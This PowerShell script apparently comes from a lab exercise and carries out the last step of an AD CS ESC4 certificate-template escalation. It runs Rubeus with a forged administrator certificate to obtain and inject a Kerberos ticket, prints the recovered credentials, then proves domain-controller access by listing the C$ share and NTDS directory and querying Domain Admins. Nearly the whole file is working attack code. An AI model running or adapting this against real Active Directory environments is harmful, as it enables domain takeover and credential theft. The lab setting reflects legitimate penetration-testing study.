<#
W3B-06c-srv01-esc4-proof.ps1
Wave 3 block 2: ESC4 Windows proof, final step.

The PFX Certify produced is a BER-encoded PKCS#12 (indefinite length, no MAC)
that .NET and therefore Rubeus refuse to load. It was re-encoded as DER with
openssl on Kali and copied back; this script runs Rubeus with the DER PFX,
prints the full credential block, then proves the ticket with a DC-only path.
#>

param(
    [string]$Mac,
    [string]$Pfx = 'C:\lab\w3\esc4\esc4.pfx',
    [string]$TargetUser = 'administrator'
)

$ErrorActionPreference = 'Continue'
$work = 'C:\lab\w3\esc4'
$log = "$work\attack-windows-3.txt"
function T { param([string]$s) $s | Tee-Object -FilePath $log -Append }
"### ESC4 Windows proof, $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss') local" | Set-Content -Path $log -Encoding UTF8

T "pfx: $Pfx"
T '--- whoami (harness identity) ---'
(cmd /c "whoami 2>&1") | ForEach-Object { T "  $_" }
T '--- klist before ---'
(klist 2>&1) | ForEach-Object { T "  $_" }

T ''
T "`$ Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:$Pfx /getcredentials /ptt /nowrap"
$rb = & C:\tools\Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:$Pfx /getcredentials /ptt /nowrap 2>&1
$rb | ForEach-Object { T "$_" }

T ''
T '--- klist after ---'
(klist 2>&1) | ForEach-Object { T "$_" }

T ''
T '--- proof 1: DC system share ---'
(cmd /c "dir \\dc01.lab.local\c$ 2>&1") | ForEach-Object { T "$_" }
T ''
T '--- proof 2: the DC database directory ---'
(cmd /c "dir \\dc01.lab.local\c$\Windows\NTDS 2>&1") | ForEach-Object { T "$_" }
T ''
T '--- proof 3: a domain-only operation (net group) ---'
(cmd /c "net group \"Domain Admins\" /domain 2>&1") | ForEach-Object { T "$_" }
Write-Host 'RESULT: ESC4_WINDOWS_PROOF_DONE'
